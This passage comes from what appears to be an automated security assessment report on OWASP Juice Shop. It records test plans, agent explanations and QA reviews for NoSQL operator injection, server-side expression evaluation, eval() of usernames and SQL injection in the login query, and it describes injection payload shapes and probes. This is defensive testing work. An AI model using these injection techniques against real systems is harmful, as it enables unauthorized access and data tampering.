Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: id accepts a NoSQL operator object like $ne causing the filter to match multiple reviews instead of
    one, allowing bulk overwrite.
```

**Test agent's explanation** (not proof)

```text
The route accepts a NoSQL operator object as the review id filter without any ownership or type check. Engine-error control probe confirmed the id field is spliced unsanitized into the MongoDB query: a syntax-breaking $regex value caused a 500 engine error while its balanced counterpart succeeded with 200, proving the input reaches the query engine as a raw operator rather than being treated as a literal id. This matches the source at updateProductReviews.ts:18 where req.body.id is used directly as the _id filter with multi:true and no author comparison, allowing a logged-in user to bulk-modify reviews belonging to other authors.
```

**Other observations** (not verified)

```text
Baseline review belongs to admin@juice-sh.op; account-1 was able to send an operator-object id without any ownership rejection, matching the absent-at-sink control noted in source.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-2.png`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unsanitized into findOne/update filters; sending {$ne:-1} as id should match
    an existing review and increment its likesCount, while a baseline string id matches only that review and a negative
    nonexistent id matches none.
- step: 11
  path: /rest/products/reviews
  hypothesis: id is used unchanged in findOne/update filters; sending {"$ne":-1} should match an existing review
    and return success (no error), while a nonexistent id like -1 returns the literal 'Not found' error.
```

**Test agent's explanation** (not proof)

```text
Source confirms req.body.id flows unsanitized into findOne/update filters (routes/likeProductReviews.ts:25), consistent with the reported NoSQL operator injection. However, this finding's only writable input is 'id' itself, which must carry the injection object/value; there is no other field or path segment to carry the required marker per VER-014, so the write-control experiment could not be executed (step 12 refused for lacking the marker). The earlier error_probe control set (steps 5-8) also did not show an engine-error distinction. No successful behavioural-difference proof could be completed within the write constraints.
```

**Other observations** (not verified)

```text
req.body.id is used unchanged as _id in findOne and update filters without type validation (routes/likeProductReviews.ts:18-25), matching the described sink.
The write-control marker requirement could not be satisfied because the sole body field (id) is the injection target itself.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 12, where control 'baseline #1' got no answer
Derived request: POST /rest/products/reviews, resolved from the source before the test. Reason: server.ts:673 registers it for a handler of routes/likeProductReviews.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms req.body.id flows unsanitized into findOne/update _id filters at routes/likeProductReviews.ts:25, establishing the prerequisite sink.
QA interpretation from review 1. Step 9 (observed). Engine-error probes with $regex metacharacters (steps 5-8) returned consistent 400/404 status pairs without any distinguishing engine-level error, so no syntax-break signal was obtained.
QA interpretation from review 1. Step 13 (open). The planned write-control experiment (positive/negative $in/$nin candidates) could not execute because step 12's baseline write was refused for lacking the required VER-014 marker, leaving the behavioral-difference proof incomplete.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-049"></a>
<details>
<summary>T-049: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /b2b/v2/orders
  hypothesis: Control-character probe to check if orderLinesData is parsed as a code expression vs literal data,
    prior to name_template test.
- step: 22
  path: /b2b/v2/orders
  hypothesis: If orderLinesData is evaluated server-side as code, referencing a known in-scope identifier succeeds
    (200) while an unknown identifier throws ReferenceError (500/err), proving code evaluation without a returned
    result.
```

**Test agent's explanation** (not proof)

```text
The name_template experiment proved that orderLinesData is evaluated as code server-side: expressions referencing known in-scope identifiers (undefined, Number) consistently returned 200, while expressions referencing fresh unknown identifiers consistently returned 500 (ReferenceError), across two repeated rounds. This confirms code evaluation of attacker-controlled input via notevil/vm, matching the finding's sink. However, no computed result was returned to the client and no sandbox escape or out-of-band side effect was demonstrated, so full exploitation (e.g. RCE/data exfiltration) is not shown.
```

**Other observations** (not verified)

```text
Control-character probe (steps 5-20) did not isolate a syntax-specific engine error since both break and balance variants errored, consistent with notevil's narrow expression grammar rather than proving/disproving injection by itself.
The vm timeout and notevil sandbox were not bypassed in this test; only code evaluation was demonstrated, not escape.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment proof held: steps 23, 24, 25, 26, 27, 28, 29, 30
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 22 (observed). Repeated name-error experiment (two unknown identifiers vs two known in-scope identifiers, run twice) consistently showed 500/ReferenceError for fresh unknown names and 200 for known names, establishing that orderLinesData is evaluated as a JS expression server-side rather than treated as literal/opaque data, and confirming the challenge-enabled vm/notevil code path is actually reachable at runtime.
QA interpretation from review 1. Step 31 (observed). Verdict correctly limited to shown-without-exploit: code evaluation of attacker input is demonstrated via the boolean name-error pattern, but no computed result is returned to the client and no sandbox escape, resource exhaustion, or out-of-band effect was attempted/observed, so RCE or notevil-bypass is left unproven and appropriately not claimed.
QA interpretation from review 1. Step 21 (open). Initial control-character probe (steps 5-20) was inconclusive because both the syntax-breaking and balanced counterpart strings produced the same 500 error, so it did not by itself distinguish code-evaluation from parse-time failure; this was correctly abandoned in favor of the stronger name-based ReferenceError test rather than used as supporting evidence.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /profile
  hypothesis: Probe control characters on username form field before injection template, as required.
- step: 4
  path: /profile
  hypothesis: 'Username field set to #{...} is eval()''d server-side; a harmless arithmetic expression should be
    evaluated and reflected in the rendered profile page, proving code execution.'
```

**Test agent's explanation** (not proof)

```text
The accepted injection plan's generated controls were sent as POST /profile requests only; the baseline control (step 5) returned a 302 redirect to /profile without reaching the eval() sink, which is only exercised on a subsequent GET /profile. The experiment tool reported 'proof missing' because the controls never reached the handler at routes/userProfile.ts:65, and send_controls can only be invoked once per plan (already consumed at step 7), so the required GET-stage observation of the evaluated arithmetic value could not be obtained. No request in this run shows the username being evaluated (or not) by eval(); the challenge-gate state (isChallengeEnabled) and attacker control over the sink input remain unverified at runtime. Without a successful true/false control pair reaching the sink, CWE-95 cannot be confirmed in this run.
```

**Other observations** (not verified)

```text
POST /profile with a #{...} expression redirects (302) to /profile as expected application behavior, but the one-shot send_controls mechanism did not produce a follow-up GET /profile to observe eval() output.
The usernameXssChallenge gate's enabled/disabled state in this deployment was never independently confirmed via a runtime signal.
Experiment without proof: the controls stopped at step 5, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). Baseline POST /profile with plain username returned 302 redirect to /profile, confirming the POST handler accepts and stores the username but does not itself eval it.
QA interpretation from review 1. Step 8 (open). Attempted to send an alternate/custom expression payload was refused since it didn't match the pre-accepted candidate set; no GET /profile was ever issued to observe the eval outcome, leaving the core hypothesis untested at the sink.
QA interpretation from review 2. Step 5 (observed). Baseline POST /profile returned 302 redirect without reaching the eval() sink at routes/userProfile.ts:65, confirming the sink was never exercised.
QA interpretation from review 2. Step 7 (observed). send_controls could only be invoked once per plan; a second attempt was refused, preventing a follow-up GET /profile to observe the sink's output.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms routes/userProfile.ts:65 evaluates eval() on a stored username matching #{...}, with no sanitization. However, the finding only names GET /profile (login) as an allowed request; the write needed to set the malicious username (POST /profile, found in routes/updateUserProfile.ts) was refused by the tooling as out of scope for this finding, both as a direct plan_test and as a derive_request from the source evidence. Without permission to set the vulnerable username value, the eval sink cannot be exercised through the finding's declared routes, so the mechanism cannot be proven at runtime within the allowed scope.
```

**Other observations** (not verified)

```text
Static source (step 1) shows an eval() sink on stored username at routes/userProfile.ts:65 with no validation before it.
The prerequisite write route POST /profile (step 3) exists but is not an allowed request for this finding, so the #{code} payload could not be stored and then triggered via GET /profile.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms eval(code) at userProfile.ts:65 runs code extracted from a stored username matching #{...}, with no sanitization, behind the usernameXssChallenge feature flag.
QA interpretation from review 1. Step 3 (observed). Source confirms POST /profile (updateUserProfile.ts) is the only write path that sets user.username from req.body.username, i.e. the prerequisite to plant a #{code} payload.
QA interpretation from review 1. Step 6 (open). plan_test for POST /profile to set the malicious username was refused as out of the finding's allowed routes (GET /profile only), so the eval sink could not be exercised at runtime.
QA interpretation from review 1. Step 7 (open). derive_request from the step 3 source evidence for POST /profile was also refused for lacking recorded evidence of that request, confirming the write path is out of scope for this variant rather than a tooling oversight.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: Testing whether control characters break the raw SQL query built from the email field.
```

**Test agent's explanation** (not proof)

```text
The error-probe control demonstrated that the email field is interpolated unsanitized into the raw SQL login query at routes/login.ts:34. An unbalanced single quote caused a backend SQL engine error (status 500, engine_error true) while the balanced counterpart (two quotes) did not (status 401, engine_error false), reproduced twice. Double-quote and backtick characters had no effect, consistent with a single-quoted string literal in the SQL, matching the finding's described mechanism. This confirms the injectable query can have its logic altered via a crafted email value, the root cause enabling the described authentication bypass.
```

**Other observations** (not verified)

```text
TOTP/JWT issuance effect itself was not separately exercised in this run; proof relies on the evidenced SQL-breaking behavioural difference as required by the proof method.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-006 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-006: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding's evidenced sink (routes/userProfile.ts:90, eval of username matching #{...}) is only reachable via GET /profile, which is the sole route resolved for this finding. Setting an attacker-controlled username requires POST /profile (updateUserProfile), but that route is not part of this finding's resolved requests and was refused by the controller as out of scope. Without a sanctioned way to write a #{...} payload into the username field, the eval sink's attacker-controllability cannot be exercised or proven at runtime. Source review (steps 1-4,7) confirms the vulnerable code path exists and is gated by a config flag (usernameXssChallenge) and a regex match, but this remains a static observation, not runtime proof.
```

**Other observations** (not verified)

```text
eval(code) at userProfile.ts:90 is only triggered when isChallengeEnabled(usernameXssChallenge) is true and username matches /#{(.*)}/
The only sanctioned request for this finding is GET /profile; the write path (POST /profile) needed to set a malicious username is out of the finding's declared scope and was refused twice by the controller
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms eval(code) sink at userProfile.ts:90 gated by usernameXssChallenge flag and regex match against username containing #{...}.
QA interpretation from review 1. Step 7 (observed). server.ts confirms POST /profile (updateUserProfile) is the only route that persists username, but this route is not part of this finding's resolved GET /profile scope.
QA interpretation from review 1. Step 5 (open). Attempt to send POST /profile to set a malicious username was refused as out of scope for this finding, so attacker-controllability of the eval sink could not be exercised at runtime.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>
